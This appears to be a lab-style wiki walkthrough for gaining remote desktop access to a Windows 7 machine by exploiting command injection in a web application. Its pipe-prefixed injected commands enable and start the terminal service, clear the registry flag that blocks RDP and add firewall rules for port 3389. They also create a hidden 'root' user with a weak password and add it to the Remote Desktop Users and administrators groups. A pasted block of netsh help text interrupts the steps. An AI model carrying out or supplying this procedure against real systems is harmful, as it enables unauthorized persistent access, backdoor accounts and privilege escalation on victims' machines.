Welcome to the RDPthroughCommandInjection wiki!
To check whether terminal service is running
1) |sc query state= all
This command list all the services running in  the background, we are looking for terminal services so we can search in the output for “term” and we will get the state of the service. Currently it is stopped.
 


2)  To start the terminal service
 |sc start termservice
 
The above state= start pending and another state= running is what we want in status of the above command.




3)  If above command gives an error in starting the terminal service then we should use the below mentioned command to configure termservice.
|sc config termservice start= demand

 

4) We should again try to start termservice after config command if the state = running or start pending then we are good to go.
|sc start termservice
 

5)  Terminal service has been started now one barrier is removed. Now we will remove the second barrier i.e. registry entries for terminal services. The location for terminal services registry is “hklm\system\currentcontrolset\control\Terminal Server”
To check the registry flag fSenyTSConnections responsible for terminal access we will use below command.
|reg query "hklm\system\currentcontrolset\control\Terminal Server" /v fDenyTSConnections

 
The output clearly shows the value of fDenyTSConnections flag is set as 1 which means terminal connections to the system are denied by default.
6) Clearly we can see above registry flag has a value 1, which denies terminal connections to the end system.
Now we need to set this value to 0 in order to enable terminal connections.

|reg add "hklm\system\currentcontrolset\control\Terminal Server" /v fDenyTSConnections /f /t REG_DWORD /d 0

 


7) Now we will check the above added value 

|reg query "hklm\system\currentcontrolset\control\Terminal Server" /v fDenyTSConnections

 

We can see that the value has been changed from 1 to 0 i.e. terminal connections have been allowed now. The second barrier has been removed.

8) To check if the service is started we will check the default port for terminal service or RDP 3389 using nmap. Open terminal session on Kali linux and run the below mentioned command.
Nmap <IP Address> -p 3389
Where IP Address is the IP of the target server.
 
 
 As we can see we are not sure if the port is open or not because it is showing as filtered due to firewall of the target machine being turned on.

9) We can further verify if terminal services are running using netstat command.
|netstat -na | find "3389"
 
The output screenshot above clearly shows that the service is running in listening mode at 3389 port. But since the firewall is turned on we are not able nmap the port as open.
10) We will then allow RDP or remote desktop through the firewall using following command

|netsh firewall set service type=REMOTEDESKTOP mode=enable scope=custom addresses=192.168.26.130

// This works in windows server 2003 and Windows Xp 
The syntax supplied for this command is not valid from windows server 2008 onwards as well as in windows 7 to 10. Check help for the correct syntax.

set service
      [ type = ] FILEANDPRINT|REMOTEADMIN|REMOTEDESKTOP|UPNP|ALL
      [ [ mode = ] ENABLE|DISABLE
        [ scope = ] ALL|SUBNET|CUSTOM
        [ addresses = ] addresses
        [ profile = ] CURRENT|DOMAIN|STANDARD|ALL ]

  Sets firewall service configuration.

  Parameters:

  type - Service type.
      FILEANDPRINT  - File and printer sharing.
      REMOTEADMIN   - Remote administration.
      REMOTEDESKTOP - Remote assistance and remote desktop.
      UPNP          - UPnP framework.
      ALL           - All types.

  mode - Service mode (optional).
      ENABLE  - Allow through firewall (default).
      DISABLE - Do not allow through firewall.

  scope - Service scope (optional).
      ALL    - Allow all traffic through firewall.
      SUBNET - Allow only local network (subnet) traffic through firewall.
      CUSTOM - Allow only specified traffic through firewall.

  addresses - Custom scope addresses (optional).
              This comma-separated scope can contain IPv4 addresses,
              IPv6 addresses, subnets, ranges, or the keyword LocalSubnet.

  profile - Configuration profile (optional).
      CURRENT  - Applies to the active profile.  Active profile can be domain,
                 standard (i.e. private), or public. (default).
      DOMAIN   - Applies to the domain profile.
      STANDARD - Applies to the standard (i.e. private) profile.
      ALL      - Applies to the domain and standard (i.e. private) profile.
                 Does not apply to the public profile.

  Remarks: 'scope' must be 'CUSTOM' to specify 'addresses'.
           `addresses' can not contain Unspecified or Loopback addresses.

  Examples:

      set service FILEANDPRINT
      set service REMOTEADMIN DISABLE
      set service REMOTEDESKTOP ENABLE CUSTOM
          157.60.0.1,172.16.0.0/16,10.0.0.0/255.0.0.0,
          12AB:0000:0000:CD30::/60,LocalSubnet
      set service type=UPNP
      set service type=REMOTEADMIN mode=ENABLE scope=SUBNET
      set service type=REMOTEDESKTOP mode=ENABLE scope=CUSTOM
          addresses=157.60.0.1,172.16.0.0/16,10.0.0.0/255.0.0.0,
          12AB:0000:0000:CD30::/60,LocalSubnet

      IMPORTANT: "netsh firewall" is deprecated;
      use "netsh advfirewall firewall" instead.
      For more information on using "netsh advfirewall firewall" commands
 Instead of "netsh firewall", see KB article 947709 at http://go.microsoft.com/fwlink/?linkid=121488 
13) To list all firewall rules use following command:
 |netsh advfirewall firewall show rule name=all
 

14) Delete a particular firewall rule:
|netsh advfirewall firewall delete rule name="Remote Desktop (TCP-In)"

 

15) Add new firewall rule to allow port 3389 which is a default port for remote desktop for ip 192.168.16.129 which is Ip of this VM

|netsh advfirewall firewall add rule name="open port 3389" dir=in action=allow protocol=tcp remoteip=192.168.16.129 localport=3389
 



16) Check for the rule implementation by 
|netsh advfirewall firewall show rule name=all
 
17)  To check if the service is started we will check the default port for terminal service or RDP 3389 using nmap.
Nmap <IP Address> -p 3389
 
The output above clearly shows the ports have been enabled/opened in firewall.

18) Now that service is running, Registry is enabled for remote connections and firewall rule has been enabled for termservice default port 3389
We will check and try to login with grdesktop application on the target machine which is windows 7.
Note: Please change OS version from NT/2000 to XP/2003 in logon settings of grdesktop tool.
 

Then enter the remote target machine's IP in computer textbox and click on execute.
 

19) Now since there is no user present on the target machine, we will create one using: net user <username> <password> /add though command injection vulnerability of web application.
|net user root toor /add

 

20) Now we can try to login  to the remote target machine using the user created but since this user is not present in the remote desktop users Group of target machine it will throw an error if we try to login, we will still try to login using same credentials as above just for knowing what error it throws.

 
21) Finally we will add the user created above to Remote Desktop Users group.
|net localgroup "Remote Desktop Users" root /add

 
22) Now we will be able to login successfully if everything worked right.
 
Click Yes
 
If remote user doesn’t respond you will be logged in 30 seconds.
 
23) We can also escalate privileges of user root further by adding it to administrators group
|net localgroup "administrators" root /add
 

